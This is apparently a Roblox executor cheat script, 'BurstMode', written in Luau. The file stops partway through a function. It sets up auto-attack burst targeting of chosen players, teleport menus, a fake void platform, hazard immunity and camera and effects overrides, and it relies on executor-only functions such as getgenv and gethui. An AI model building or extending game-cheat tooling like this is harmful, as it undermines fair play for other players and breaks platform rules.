--!strict
-- BU+4_7.lua (BurstMode 3.12 + Square Scrollable Menu + 100-stud camera tether + Yellow Void Platform at Y=-124, 95% transparent)

local Players = game:GetService("Players")
local UserInputService = game:GetService("UserInputService")
local RunService = game:GetService("RunService")
local Workspace = game:GetService("Workspace")
local TweenService = game:GetService("TweenService")
local Lighting = game:GetService("Lighting")

local player = Players.LocalPlayer
local backpack = player:WaitForChild("Backpack")
local playerGui = player:WaitForChild("PlayerGui")

local BASE_DETECT_RANGE = 5
local KILL_BURST_COUNT = 3
local KILL_BURST_INTERVAL = 0
local MIN_ATTACK_GAP = 0
local KILL_HOLD_SEC = 0.35
local FLOOR_SPAWN_POS = Vector3.new(-197, 1163, -122)

local C_AT_BG = Color3.fromRGB(28, 28, 30)
local C_AT_RING_OUTER = Color3.fromRGB(255, 255, 255)
local C_AT_RING_MID = Color3.fromRGB(205, 205, 210)
local C_AT_CORE_OFF = Color3.fromRGB(235, 235, 240)
local C_AT_CORE_ON = Color3.fromRGB(255, 255, 255)

local TOGGLE_DIAMETER = 56
local SPECIAL_GLOW_USERNAME = "oioioi_qw"
local NEAR_DIM_RADIUS = 15

local isDestroyed = false
local conns, charConns = {}, {}
local function track(c)
	if c then table.insert(conns, c) end
	return c
end

local char, hum, root = nil, nil, nil
local hbConn = nil
local autoAttack = false
local burstRunning = false
local lockedTool, lastToolName, swappingTool = nil, nil, false
local hazardGuardedParts = {}
local hazardScanTimer = 0
local hazardImmTimer = 0
local hazardOverlap = OverlapParams.new()
hazardOverlap.MaxParts = 48
local customFloorPart = nil
local CUSTOM_FLOOR_Y = -124
local CUSTOM_FLOOR_THICKNESS = 2
local CUSTOM_FLOOR_SPAN = 4096
local airPlatformEnabled = true
local airPlatformPart = nil
local airPlatformY = -124
local iceGuardTimer = 0
local lastIceJumpTick = 0
local attackSpeedMode = "DEFAULT" -- "DEFAULT" | "FPS"
local includeFriends = false
local extraToggleState = false
local glowBoostEnabled = false -- false: 5x softer outline, no aura/shadow | true: current full glow
local fovBetaEnabled = false -- 5th menu switch toggle: "FOV beta"
local lastAttackTick = 0
local fpsAccumulator = 0

-- FOV beta guard state (smooth position-only tether + FOV lock + camera shake damping + post FX guard)
local FOV_BETA_BIND_NAME = "BU4_FovBeta_CameraLock"
local fovBetaConfig = {
	LockFov = true,
	BaseFov = 70,
	FovTolerance = 0.35,

	AntiCameraShake = true,
	ShakeSnapStrength = 0.55,
	ShakeDeltaThreshold = 0.12,

	EnableCameraTether = true,
	MaxCameraDistance = 100,
	SoftBandDistance = 88,
	KeepCameraRotation = true,
	MinFollowSpeed = 18,
	MaxFollowSpeed = 140,
	VelocityMatchWeight = 0.35,
	RestoreCameraTypeOnTether = false,
	HardSnapDistance = 420,

	DisableVisualEffects = true,
	DestroyEffects = false,
	EffectKeepNames = {},
}

local fovBetaState = {
	LastCleanCamCFrame = nil,
	Tethering = false,
	BoundRender = false,
	ConnCamDescAdded = nil,
	ConnLightingDescAdded = nil,
	ConnCamChanged = nil,
	DisabledEffects = {},
}

local EFFECT_CLASSES = {
	ColorCorrectionEffect = true,
	BlurEffect = true,
	BloomEffect = true,
	SunRaysEffect = true,
	DepthOfFieldEffect = true,
}

local glowRigByChar = {}
local nearDimHighlights = {}

-- Fall Damping removed in 2.1H

-- Built-in /tp friend command state
local TP_DETECT_RANGE = 3000
local TP_RESPAWN_DISTANCE = 60
local pendingFriendTp = nil -- { userId = number, name = string, attemptsLeft = number, expiresAt = number }
local tpBusy = false

-- Persistent custom burst target storage via getgenv() (with _G fallback)
local function getPersistEnv()
	local ok, env = pcall(function()
		if type(getgenv) == "function" then
			return getgenv()
		end
		return _G
	end)
	if ok and type(env) == "table" then
		return env
	end
	return _G
end

local persistEnv = getPersistEnv()
if type(persistEnv.__BurstCustomTargets) ~= "table" then
	persistEnv.__BurstCustomTargets = {}
end
local customBurstTargets = persistEnv.__BurstCustomTargets -- [tostring(userId)] = true

local TOGGLE_POS_FILE = "BurstMode_2.1H_toggle_pos.txt"
if type(persistEnv.__BurstTogglePos) ~= "table" then
	persistEnv.__BurstTogglePos = nil
end

local function loadSavedToggleRatio()
	if type(isfile) == "function" and type(readfile) == "function" then
		local okE, exists = pcall(isfile, TOGGLE_POS_FILE)
		if okE and exists then
			local okR, raw = pcall(readfile, TOGGLE_POS_FILE)
			if okR and type(raw) == "string" then
				local sx, sy = string.match(raw, "^%s*([%-%.%d]+)%s*,%s*([%-%.%d]+)%s*$")
				local rx, ry = tonumber(sx), tonumber(sy)
				if rx and ry and rx == rx and ry == ry then
					rx = math.clamp(rx, 0, 1)
					ry = math.clamp(ry, 0, 1)
					persistEnv.__BurstTogglePos = { x = rx, y = ry }
					return rx, ry
				end
			end
		end
	end
	local cached = persistEnv.__BurstTogglePos
	if type(cached) == "table" and type(cached.x) == "number" and type(cached.y) == "number" then
		return math.clamp(cached.x, 0, 1), math.clamp(cached.y, 0, 1)
	end
	return 0.75, 0.20
end

local function saveToggleRatio(rx, ry)
	rx = math.clamp(tonumber(rx) or 0.75, 0, 1)
	ry = math.clamp(tonumber(ry) or 0.20, 0, 1)
	persistEnv.__BurstTogglePos = { x = rx, y = ry }
	if type(writefile) == "function" then
		pcall(writefile, TOGGLE_POS_FILE, string.format("%.6f,%.6f", rx, ry))
	end
end

local savedToggleRatioX, savedToggleRatioY = loadSavedToggleRatio()

if type(persistEnv.__BurstTpPlayerCache) ~= "table" then
	persistEnv.__BurstTpPlayerCache = {}
end
local tpPlayerCache = persistEnv.__BurstTpPlayerCache -- [tostring(userId)] = { userId, name, displayName, lastSeen }

local function syncTpPlayerCache()
	local now = os.clock()
	for _, op in ipairs(Players:GetPlayers()) do
		if op ~= player then
			local key = tostring(op.UserId)
			tpPlayerCache[key] = {
				userId = op.UserId,
				name = op.Name,
				displayName = op.DisplayName,
				lastSeen = now,
			}
		end
	end
end

local function hasAnyCustomBurstTarget()
	for _, v in pairs(customBurstTargets) do
		if v == true then return true end
	end
	return false
end

local function isCustomBurstTarget(op)
	if not op then return false end
	return customBurstTargets[tostring(op.UserId)] == true
end

-- ============================================================================
-- FOV beta helpers (FX suppression/restore + smooth position-only tether)
-- ============================================================================
local function fovBeta_neutralizeEffect(inst)
	if not fovBetaEnabled or not fovBetaConfig.DisableVisualEffects then return end
	if not inst or not EFFECT_CLASSES[inst.ClassName] then return end
	if fovBetaConfig.EffectKeepNames[inst.Name] then return end

	if fovBetaState.DisabledEffects[inst] == nil then
		local prevEnabled = true
		pcall(function() prevEnabled = (inst :: any).Enabled end)
		fovBetaState.DisabledEffects[inst] = prevEnabled
	end

	if fovBetaConfig.DestroyEffects then
		pcall(function() inst:Destroy() end)
	else
		local ok = pcall(function() (inst :: any).Enabled = false end)
		if not ok then
			pcall(function() inst:Destroy() end)
		end
	end
end

local function fovBeta_sweepEffects()
	if not fovBetaEnabled or not fovBetaConfig.DisableVisualEffects then return end
	for _, inst in ipairs(Lighting:GetDescendants()) do
		fovBeta_neutralizeEffect(inst)
	end
	local cam = Workspace.CurrentCamera
	if cam then
		for _, inst in ipairs(cam:GetDescendants()) do
			fovBeta_neutralizeEffect(inst)
		end
	end
end

local function fovBeta_restoreEffects()
	for inst, prevEnabled in pairs(fovBetaState.DisabledEffects) do
		if inst and inst.Parent then
			pcall(function()
				(inst :: any).Enabled = (prevEnabled == true)
			end)
		end
		fovBetaState.DisabledEffects[inst] = nil
	end
end

local function fovBeta_hookEffectWatchers()
	if fovBetaState.ConnCamDescAdded then
		pcall(function() fovBetaState.ConnCamDescAdded:Disconnect() end)
		fovBetaState.ConnCamDescAdded = nil
	end
	if fovBetaState.ConnLightingDescAdded then
		pcall(function() fovBetaState.ConnLightingDescAdded:Disconnect() end)
		fovBetaState.ConnLightingDescAdded = nil
	end
	if fovBetaState.ConnCamChanged then
		pcall(function() fovBetaState.ConnCamChanged:Disconnect() end)
		fovBetaState.ConnCamChanged = nil
	end
	if not fovBetaEnabled then return end

	fovBetaState.ConnLightingDescAdded = Lighting.DescendantAdded:Connect(fovBeta_neutralizeEffect)
	local cam = Workspace.CurrentCamera
	if cam then
		fovBetaState.ConnCamDescAdded = cam.DescendantAdded:Connect(fovBeta_neutralizeEffect)
	end
	fovBetaState.ConnCamChanged = Workspace:GetPropertyChangedSignal("CurrentCamera"):Connect(function()
		fovBetaState.LastCleanCamCFrame = nil
		fovBetaState.Tethering = false
		if fovBetaState.ConnCamDescAdded then
			pcall(function() fovBetaState.ConnCamDescAdded:Disconnect() end)
			fovBetaState.ConnCamDescAdded = nil
		end
		local newCam = Workspace.CurrentCamera
		if newCam and fovBetaEnabled then
			fovBetaState.ConnCamDescAdded = newCam.DescendantAdded:Connect(fovBeta_neutralizeEffect)
			fovBeta_sweepEffects()
		end
	end)
end

local function fovBeta_getAnchorPart()
	local c = player.Character or char
	if not c then return nil end
	local hrp = c:FindFirstChild("HumanoidRootPart")
	if hrp and hrp:IsA("BasePart") then return hrp end
	local head = c:FindFirstChild("Head")
	if head and head:IsA("BasePart") then return head end
	return nil
end

local function fovBeta_stepCamera(dt)
	if isDestroyed or not fovBetaEnabled then return end
	local cam = Workspace.CurrentCamera
	if not cam then return end

	local safeDt = math.clamp(dt, 1 / 240, 0.1)

	-- 1. FOV lock
	if fovBetaConfig.LockFov then
		if math.abs(cam.FieldOfView - fovBetaConfig.BaseFov) > fovBetaConfig.FovTolerance then
			cam.FieldOfView = fovBetaConfig.BaseFov
		end
	end

	-- 2. 50-stud smooth position-only tether (no forced rotation re-alignment)
	local anchor = fovBeta_getAnchorPart()
	if fovBetaConfig.EnableCameraTether and anchor then
		local anchorPos = anchor.Position
		local camPos = cam.CFrame.Position
		local delta = camPos - anchorPos
		local dist = delta.Magnitude

		if dist >= fovBetaConfig.MaxCameraDistance then
			fovBetaState.Tethering = true
			if fovBetaConfig.RestoreCameraTypeOnTether then
				local h = (player.Character or char) and (player.Character or char):FindFirstChildOfClass("Humanoid")
				if h and cam.CameraSubject ~= h then
					cam.CameraSubject = h
				end
				if cam.CameraType == Enum.CameraType.Scriptable or cam.CameraType == Enum.CameraType.Fixed then
					cam.CameraType = Enum.CameraType.Custom
				end
			end
		elseif dist <= fovBetaConfig.SoftBandDistance then
			fovBetaState.Tethering = false
		end

		if fovBetaState.Tethering and dist > 1e-4 then
			local dirToCam = delta / dist
			local targetPos = anchorPos + dirToCam * fovBetaConfig.MaxCameraDistance

			if dist >= fovBetaConfig.HardSnapDistance then
				local rotOnly = cam.CFrame.Rotation
				cam.CFrame = CFrame.fromMatrix(targetPos, rotOnly.XVector, rotOnly.YVector, rotOnly.ZVector)
				fovBetaState.Tethering = false
			else
				local excess = math.max(0, dist - fovBetaConfig.MaxCameraDistance)
				local speedT = math.clamp(excess / 60, 0, 1)
				local followSpeed = fovBetaConfig.MinFollowSpeed + (fovBetaConfig.MaxFollowSpeed - fovBetaConfig.MinFollowSpeed) * speedT
				local alpha = 1 - math.exp(-followSpeed * safeDt)

				local nextPos = camPos:Lerp(targetPos, alpha)
				local charVel = anchor.AssemblyLinearVelocity
				if charVel.Magnitude > 1 then
					nextPos += charVel * (safeDt * fovBetaConfig.VelocityMatchWeight * math.clamp(speedT + 0.25, 0, 1))
				end

				if fovBetaConfig.KeepCameraRotation then
					local rotOnly = cam.CFrame.Rotation
					cam.CFrame = CFrame.fromMatrix(nextPos, rotOnly.XVector, rotOnly.YVector, rotOnly.ZVector)
				else
					cam.CFrame = CFrame.new(nextPos) * cam.CFrame.Rotation
				end
			end

			fovBetaState.LastCleanCamCFrame = cam.CFrame
			return
		end
	end

	-- 3. Earthquake / hit camera shake damping (position-only smoothing)
	if fovBetaConfig.AntiCameraShake then
		local current = cam.CFrame
		local prev = fovBetaState.LastCleanCamCFrame
		if prev then
			local posDelta = (current.Position - prev.Position).Magnitude
			if posDelta > fovBetaConfig.ShakeDeltaThreshold and posDelta < 25 then
				local alpha = math.clamp(fovBetaConfig.ShakeSnapStrength, 0, 1)
				local blendedPos = current.Position:Lerp(prev.Position, alpha)
				local rotOnly = current.Rotation
				cam.CFrame = CFrame.fromMatrix(blendedPos, rotOnly.XVector, rotOnly.YVector, rotOnly.ZVector)
			end
		end
		local smooth = 1 - math.exp(-18 * safeDt)
		fovBetaState.LastCleanCamCFrame = if prev then prev:Lerp(cam.CFrame, smooth) else cam.CFrame
	end
end

local function setFovBetaEnabled(enabled)
	fovBetaEnabled = (enabled == true)
	fovBetaState.LastCleanCamCFrame = nil
	fovBetaState.Tethering = false

	if fovBetaEnabled then
		fovBeta_hookEffectWatchers()
		fovBeta_sweepEffects()
		if not fovBetaState.BoundRender then
			local priority = Enum.RenderPriority.Camera.Value + 1
			pcall(function()
				RunService:BindToRenderStep(FOV_BETA_BIND_NAME, priority, fovBeta_stepCamera)
				fovBetaState.BoundRender = true
			end)
		end
	else
		if fovBetaState.BoundRender then
			pcall(function() RunService:UnbindFromRenderStep(FOV_BETA_BIND_NAME) end)
			fovBetaState.BoundRender = false
		end
		if fovBetaState.ConnCamDescAdded then
			pcall(function() fovBetaState.ConnCamDescAdded:Disconnect() end)
			fovBetaState.ConnCamDescAdded = nil
		end
		if fovBetaState.ConnLightingDescAdded then
			pcall(function() fovBetaState.ConnLightingDescAdded:Disconnect() end)
			fovBetaState.ConnLightingDescAdded = nil
		end
		if fovBetaState.ConnCamChanged then
			pcall(function() fovBetaState.ConnCamChanged:Disconnect() end)
			fovBetaState.ConnCamChanged = nil
		end
		fovBeta_restoreEffects()
	end
end

-- Prevent duplicate execution and clean up existing BurstOnlyGui
if _G.__BurstModeCleanup then
	pcall(_G.__BurstModeCleanup)
end
for _, container in ipairs({ playerGui, game:GetService("CoreGui") }) do
	pcall(function()
		for _, child in ipairs(container:GetChildren()) do
			if child:IsA("ScreenGui") and child.Name == "BurstOnlyGui" then
				child:Destroy()
			end
		end
	end)
end
pcall(function()
	if type(gethui) == "function" then
		local h = gethui()
		if h then
			for _, child in ipairs(h:GetChildren()) do
				if child:IsA("ScreenGui") and child.Name == "BurstOnlyGui" then
					pcall(function() child:Destroy() end)
				end
			end
		end
	end
end)

local gui = Instance.new("ScreenGui")
gui.Name = "BurstOnlyGui"
gui.ResetOnSpawn = false
gui.DisplayOrder = 2147483647
gui.ZIndexBehavior = Enum.ZIndexBehavior.Sibling
gui.Enabled = true
pcall(function() gui.IgnoreGuiInset = true end)
do
	local mounted = false
	pcall(function()
		if type(gethui) == "function" then
			local h = gethui()
			if h then
				gui.Parent = h
				mounted = true
			end
		end
	end)
	if not mounted then
		pcall(function()
			local cg = game:GetService("CoreGui")
			if cg then
				gui.Parent = cg
				mounted = true
			end
		end)
	end
	if not mounted then
		gui.Parent = playerGui
	end
end

local function clearGlowRigs()
	for mdl, rig in pairs(glowRigByChar) do
		if rig then
			for _, inst in ipairs(rig) do
				pcall(function() if inst and inst.Parent then inst:Destroy() end end)
			end
		end
		glowRigByChar[mdl] = nil
	end
end

local function clearNearDimHighlights()
	for mdl, hl in pairs(nearDimHighlights) do
		pcall(function() if hl then hl:Destroy() end end)
		nearDimHighlights[mdl] = nil
	end
end

_G.__BurstModeCleanup = function()
	isDestroyed = true
	setFovBetaEnabled(false)
	if hbConn then pcall(function() hbConn:Disconnect() end); hbConn = nil end
	for _, c in ipairs(conns) do pcall(function() c:Disconnect() end) end
	if customFloorPart then pcall(function() customFloorPart:Destroy() end); customFloorPart = nil end
	if airPlatformPart then pcall(function() airPlatformPart:Destroy() end); airPlatformPart = nil end
	clearGlowRigs()
	clearNearDimHighlights()
	for p in pairs(hazardGuardedParts) do
		if p and p.Parent then
			pcall(function() p.CanTouch = true; p.CanQuery = true end)
		end
		hazardGuardedParts[p] = nil
	end
	for _, c in ipairs(charConns) do pcall(function() c:Disconnect() end) end
	pcall(function() if gui and gui.Parent then gui:Destroy() end end)
end

local burstBtn = Instance.new("TextButton")
burstBtn.Name = "BurstAssistiveToggle"
burstBtn.Size = UDim2.fromOffset(TOGGLE_DIAMETER, TOGGLE_DIAMETER)
burstBtn.Position = UDim2.fromScale(savedToggleRatioX, savedToggleRatioY)
burstBtn.BackgroundColor3 = C_AT_BG
burstBtn.BackgroundTransparency = 0.28
burstBtn.BorderSizePixel = 0
burstBtn.Text = ""
burstBtn.AutoButtonColor = false
burstBtn.Active = true
burstBtn.ZIndex = 999990
burstBtn.Parent = gui
Instance.new("UICorner", burstBtn).CornerRadius = UDim.new(1, 0)

local btnStroke = Instance.new("UIStroke", burstBtn)
btnStroke.Color = C_AT_RING_OUTER
btnStroke.Transparency = 0.65
btnStroke.Thickness = 1.5
btnStroke.ApplyStrokeMode = Enum.ApplyStrokeMode.Border

local ringOuter = Instance.new("Frame")
ringOuter.Size = UDim2.fromOffset(38, 38)
ringOuter.AnchorPoint = Vector2.new(0.5, 0.5)
ringOuter.Position = UDim2.fromScale(0.5, 0.5)
ringOuter.BackgroundColor3 = C_AT_RING_OUTER
ringOuter.BackgroundTransparency = 0.78
ringOuter.BorderSizePixel = 0
ringOuter.Active = false
ringOuter.ZIndex = 999991
ringOuter.Parent = burstBtn
Instance.new("UICorner", ringOuter).CornerRadius = UDim.new(1, 0)

local ringMid = Instance.new("Frame")
ringMid.Size = UDim2.fromOffset(29, 29)
ringMid.AnchorPoint = Vector2.new(0.5, 0.5)
ringMid.Position = UDim2.fromScale(0.5, 0.5)
ringMid.BackgroundColor3 = C_AT_RING_MID
ringMid.BackgroundTransparency = 0.55
ringMid.BorderSizePixel = 0
ringMid.Active = false
ringMid.ZIndex = 999992
ringMid.Parent = burstBtn
Instance.new("UICorner", ringMid).CornerRadius = UDim.new(1, 0)

local ringCore = Instance.new("Frame")
ringCore.Size = UDim2.fromOffset(20, 20)
ringCore.AnchorPoint = Vector2.new(0.5, 0.5)
ringCore.Position = UDim2.fromScale(0.5, 0.5)
ringCore.BackgroundColor3 = C_AT_CORE_OFF
ringCore.BackgroundTransparency = 0.12
ringCore.BorderSizePixel = 0
ringCore.Active = false
ringCore.ZIndex = 999993
ringCore.Parent = burstBtn
Instance.new("UICorner", ringCore).CornerRadius = UDim.new(1, 0)

local coreVerLabel = Instance.new("TextLabel")
coreVerLabel.Name = "VersionTag"
coreVerLabel.Size = UDim2.fromScale(1, 1)
coreVerLabel.BackgroundTransparency = 1
coreVerLabel.Text = "BU4"
coreVerLabel.TextColor3 = Color3.fromRGB(28, 28, 30)
coreVerLabel.TextSize = 8
coreVerLabel.Font = Enum.Font.GothamBold
coreVerLabel.TextScaled = false
coreVerLabel.ZIndex = 999995
coreVerLabel.Parent = ringCore

local SUB_TOGGLE_DIAMETER = 26
local SUB_TOGGLE_GAP = 4
local MENU_PANEL_SIZE = 216
local MENU_PANEL_HEIGHT = 216

local menuBtn = Instance.new("TextButton")
menuBtn.Name = "AssistiveMenuBtn"
menuBtn.Size = UDim2.fromOffset(SUB_TOGGLE_DIAMETER, SUB_TOGGLE_DIAMETER)
menuBtn.Position = UDim2.new(
	burstBtn.Position.X.Scale,
	burstBtn.Position.X.Offset,
	burstBtn.Position.Y.Scale,
	burstBtn.Position.Y.Offset + TOGGLE_DIAMETER + 6
)
menuBtn.BackgroundColor3 = Color3.fromRGB(36, 36, 38)
menuBtn.BackgroundTransparency = 0.28
menuBtn.BorderSizePixel = 0
menuBtn.Text = "+"
menuBtn.TextColor3 = Color3.fromRGB(242, 242, 247)
menuBtn.Font = Enum.Font.GothamBold
menuBtn.TextSize = 14
menuBtn.Active = true
menuBtn.ZIndex = 999985
menuBtn.Parent = gui
Instance.new("UICorner", menuBtn).CornerRadius = UDim.new(1, 0)

local tpMenuBtn = Instance.new("TextButton")
tpMenuBtn.Name = "AssistiveTpMenuBtn"
tpMenuBtn.Size = UDim2.fromOffset(SUB_TOGGLE_DIAMETER, SUB_TOGGLE_DIAMETER)
tpMenuBtn.Position = UDim2.new(
	burstBtn.Position.X.Scale,
	burstBtn.Position.X.Offset + SUB_TOGGLE_DIAMETER + SUB_TOGGLE_GAP,
	burstBtn.Position.Y.Scale,
	burstBtn.Position.Y.Offset + TOGGLE_DIAMETER + 6
)
tpMenuBtn.BackgroundColor3 = Color3.fromRGB(36, 36, 38)
tpMenuBtn.BackgroundTransparency = 0.28
tpMenuBtn.BorderSizePixel = 0
tpMenuBtn.Text = "TP"
tpMenuBtn.TextColor3 = Color3.fromRGB(242, 242, 247)
tpMenuBtn.Font = Enum.Font.GothamBold
tpMenuBtn.TextSize = 9
tpMenuBtn.Active = true
tpMenuBtn.AutoButtonColor = true
tpMenuBtn.ZIndex = 999986
tpMenuBtn.Parent = gui
Instance.new("UICorner", tpMenuBtn).CornerRadius = UDim.new(1, 0)

local menuDismissBackdrop = Instance.new("TextButton")
menuDismissBackdrop.Name = "AssistiveMenuBackdrop"
menuDismissBackdrop.Size = UDim2.fromScale(1, 1)
menuDismissBackdrop.Position = UDim2.fromOffset(0, 0)
menuDismissBackdrop.BackgroundColor3 = Color3.fromRGB(0, 0, 0)
menuDismissBackdrop.BackgroundTransparency = 1
menuDismissBackdrop.BorderSizePixel = 0
menuDismissBackdrop.Text = ""
menuDismissBackdrop.AutoButtonColor = false
menuDismissBackdrop.Visible = false
menuDismissBackdrop.Active = true
menuDismissBackdrop.ZIndex = 190
menuDismissBackdrop.Parent = gui

local menuPanel = Instance.new("Frame")
menuPanel.Name = "AssistiveFullMenu"
menuPanel.Size = UDim2.fromOffset(MENU_PANEL_SIZE, MENU_PANEL_HEIGHT)
menuPanel.Position = UDim2.fromScale(0.5, 0.5)
menuPanel.AnchorPoint = Vector2.new(0.5, 0.5)
menuPanel.BackgroundColor3 = Color3.fromRGB(16, 16, 18)
menuPanel.BackgroundTransparency = 0.20
menuPanel.BorderSizePixel = 0
menuPanel.Visible = false
menuPanel.Active = true
menuPanel.ZIndex = 200
menuPanel.Parent = gui
Instance.new("UICorner", menuPanel).CornerRadius = UDim.new(0, 18)

local menuStroke = Instance.new("UIStroke", menuPanel)
menuStroke.Color = Color3.fromRGB(72, 72, 76)
menuStroke.Transparency = 0.22
menuStroke.Thickness = 2

local tpPanel = Instance.new("Frame")
tpPanel.Name = "AssistiveTpMenu"
tpPanel.Size = UDim2.fromOffset(MENU_PANEL_SIZE, 216)
tpPanel.Position = menuPanel.Position
tpPanel.AnchorPoint = menuPanel.AnchorPoint
tpPanel.BackgroundColor3 = menuPanel.BackgroundColor3
tpPanel.BackgroundTransparency = menuPanel.BackgroundTransparency
tpPanel.BorderSizePixel = 0
tpPanel.Visible = false
tpPanel.Active = true
tpPanel.ZIndex = 200
tpPanel.Parent = gui
Instance.new("UICorner", tpPanel).CornerRadius = UDim.new(0, 18)

local tpStroke = Instance.new("UIStroke", tpPanel)
tpStroke.Color = menuStroke.Color
tpStroke.Transparency = menuStroke.Transparency
tpStroke.Thickness = menuStroke.Thickness

local tpSearchBox = Instance.new("TextBox")
tpSearchBox.Name = "SpecialPlayerSearchBox"
tpSearchBox.Size = UDim2.new(1, -14, 0, 46)
tpSearchBox.Position = UDim2.fromOffset(7, 10)
tpSearchBox.BackgroundColor3 = Color3.fromRGB(30, 30, 33)
tpSearchBox.BackgroundTransparency = 0.08
tpSearchBox.BorderSizePixel = 0
tpSearchBox.Text = ""
tpSearchBox.PlaceholderText = "Search player..."
tpSearchBox.PlaceholderColor3 = Color3.fromRGB(145, 145, 155)
tpSearchBox.TextColor3 = Color3.fromRGB(235, 235, 242)
tpSearchBox.Font = Enum.Font.GothamMedium
tpSearchBox.TextSize = 11
tpSearchBox.TextXAlignment = Enum.TextXAlignment.Left
tpSearchBox.ClearTextOnFocus = false
tpSearchBox.Visible = false
tpSearchBox.ZIndex = 222
tpSearchBox.Parent = tpPanel
Instance.new("UICorner", tpSearchBox).CornerRadius = UDim.new(0, 10)

local tpSearchPad = Instance.new("UIPadding")
tpSearchPad.PaddingLeft = UDim.new(0, 10)
tpSearchPad.PaddingRight = UDim.new(0, 10)
tpSearchPad.Parent = tpSearchBox

local tpListScroll = Instance.new("ScrollingFrame")
tpListScroll.Name = "FriendList"
tpListScroll.Size = UDim2.new(1, -14, 1, -20)
tpListScroll.Position = UDim2.fromOffset(7, 10)
tpListScroll.BackgroundTransparency = 1
tpListScroll.BorderSizePixel = 0
tpListScroll.ScrollBarThickness = 3
tpListScroll.CanvasSize = UDim2.fromOffset(0, 0)
tpListScroll.ZIndex = 201
tpListScroll.Parent = tpPanel

local tpListLayout = Instance.new("UIListLayout")
tpListLayout.Padding = UDim.new(0, 5)
tpListLayout.SortOrder = Enum.SortOrder.LayoutOrder
tpListLayout.Parent = tpListScroll

local function getViewportBounds()
	local cam = Workspace.CurrentCamera
	local vp = cam and cam.ViewportSize or Vector2.new(1280, 720)
	local guiSize = gui.AbsoluteSize
	local w = (guiSize.X > 10) and guiSize.X or vp.X
	local h = (guiSize.Y > 10) and guiSize.Y or vp.Y
	return w, h
end

local function syncMenuBtnAndClamp()
	if isDestroyed or not burstBtn or not burstBtn.Parent then return end
	local vpW, vpH = getViewportBounds()
	local bPos = burstBtn.Position
	local bx = bPos.X.Scale * vpW + bPos.X.Offset
	local by = bPos.Y.Scale * vpH + bPos.Y.Offset
	local totalSubW = SUB_TOGGLE_DIAMETER * 2 + SUB_TOGGLE_GAP
	local mx = math.clamp(bx + (TOGGLE_DIAMETER - totalSubW) * 0.5, 4, math.max(4, vpW - totalSubW - 4))
	local my = math.clamp(by + TOGGLE_DIAMETER + 6, 4, math.max(4, vpH - SUB_TOGGLE_DIAMETER - 4))
	menuBtn.Position = UDim2.fromOffset(math.floor(mx + 0.5), math.floor(my + 0.5))
	tpMenuBtn.Position = UDim2.fromOffset(math.floor(mx + SUB_TOGGLE_DIAMETER + SUB_TOGGLE_GAP + 0.5), math.floor(my + 0.5))

	local BOTH_GAP = 12
	local halfOffset = math.floor((MENU_PANEL_SIZE + BOTH_GAP) * 0.5 + 0.5)
	local slideInfo = TweenInfo.new(0.24, Enum.EasingStyle.Quint, Enum.EasingDirection.Out)

	local menuTargetPos = UDim2.fromScale(0.5, 0.5)
	local tpTargetPos = UDim2.fromScale(0.5, 0.5)
	if menuPanel.Visible and tpPanel.Visible then
		menuTargetPos = UDim2.new(0.5, -halfOffset, 0.5, 0)
		tpTargetPos = UDim2.new(0.5, halfOffset, 0.5, 0)
	end

	menuPanel.AnchorPoint = Vector2.new(0.5, 0.5)
	tpPanel.AnchorPoint = Vector2.new(0.5, 0.5)

	if menuPanel.Visible then
		TweenService:Create(menuPanel, slideInfo, { Position = menuTargetPos }):Play()
	else
		menuPanel.Position = menuTargetPos
	end
	if tpPanel.Visible then
		TweenService:Create(tpPanel, slideInfo, { Position = tpTargetPos }):Play()
	else
		tpPanel.Position = tpTargetPos
	end
end

local function applyToggleRatioToViewport(saveAfter)
	if isDestroyed or not burstBtn or not burstBtn.Parent then return end
	local vpW, vpH = getViewportBounds()
	local margin = 4
	local maxX = math.max(margin, vpW - TOGGLE_DIAMETER - margin)
	local maxY = math.max(margin, vpH - TOGGLE_DIAMETER - margin)
	local spanX = math.max(1, maxX - margin)
	local spanY = math.max(1, maxY - margin)
	local nextX = margin + (savedToggleRatioX * spanX)
	local nextY = margin + (savedToggleRatioY * spanY)
	burstBtn.Position = UDim2.fromOffset(math.floor(nextX + 0.5), math.floor(nextY + 0.5))
	if saveAfter then
		saveToggleRatio(savedToggleRatioX, savedToggleRatioY)
	end
	syncMenuBtnAndClamp()
end

local function clampToggleToScreen()
	if isDestroyed or not burstBtn or not burstBtn.Parent then return end
	local vpW, vpH = getViewportBounds()
	local margin = 4
	local curX = burstBtn.Position.X.Scale * vpW + burstBtn.Position.X.Offset
	local curY = burstBtn.Position.Y.Scale * vpH + burstBtn.Position.Y.Offset
	local maxX = math.max(margin, vpW - TOGGLE_DIAMETER - margin)
	local maxY = math.max(margin, vpH - TOGGLE_DIAMETER - margin)
	local nextX = math.clamp(curX, margin, maxX)
	local nextY = math.clamp(curY, margin, maxY)
	if math.abs(nextX - curX) > 0.5 or math.abs(nextY - curY) > 0.5 then
		burstBtn.Position = UDim2.fromOffset(math.floor(nextX + 0.5), math.floor(nextY + 0.5))
	end
	local spanX = math.max(1, maxX - margin)
	local spanY = math.max(1, maxY - margin)
	savedToggleRatioX = math.clamp((nextX - margin) / spanX, 0, 1)
	savedToggleRatioY = math.clamp((nextY - margin) / spanY, 0, 1)
	syncMenuBtnAndClamp()
end

local function invertColor(c)
	return Color3.new(1 - c.R, 1 - c.G, 1 - c.B)
end

local function syncBurstOuterBorder()
	if isDestroyed or not btnStroke then return end
	local tweenInfo = TweenInfo.new(0.22, Enum.EasingStyle.Quint, Enum.EasingDirection.Out)
	if attackSpeedMode == "FPS" then
		TweenService:Create(btnStroke, tweenInfo, {
			Color = Color3.fromRGB(52, 199, 89),
			Transparency = 0.12,
			Thickness = 2.5,
		}):Play()
	else
		local baseColor = autoAttack and invertColor(C_AT_RING_OUTER) or C_AT_RING_OUTER
		TweenService:Create(btnStroke, tweenInfo, {
			Color = baseColor,
			Transparency = 0.65,
			Thickness = 1.5,
		}):Play()
	end
end

local function refreshBtn()
	if isDestroyed then return end
	pcall(function() gui.DisplayOrder = 2147483647 end)
	burstBtn.ZIndex = 999990
	menuBtn.ZIndex = 999985
	tpMenuBtn.ZIndex = 999986
	clampToggleToScreen()
	burstBtn.Text = ""
	local tInfo = TweenInfo.new(0.22, Enum.EasingStyle.Quad, Enum.EasingDirection.Out)
	if autoAttack then
		TweenService:Create(burstBtn, tInfo, { BackgroundColor3 = invertColor(C_AT_BG), BackgroundTransparency = 0.15 }):Play()
		TweenService:Create(ringOuter, tInfo, { BackgroundColor3 = invertColor(C_AT_RING_OUTER), BackgroundTransparency = 0.55 }):Play()
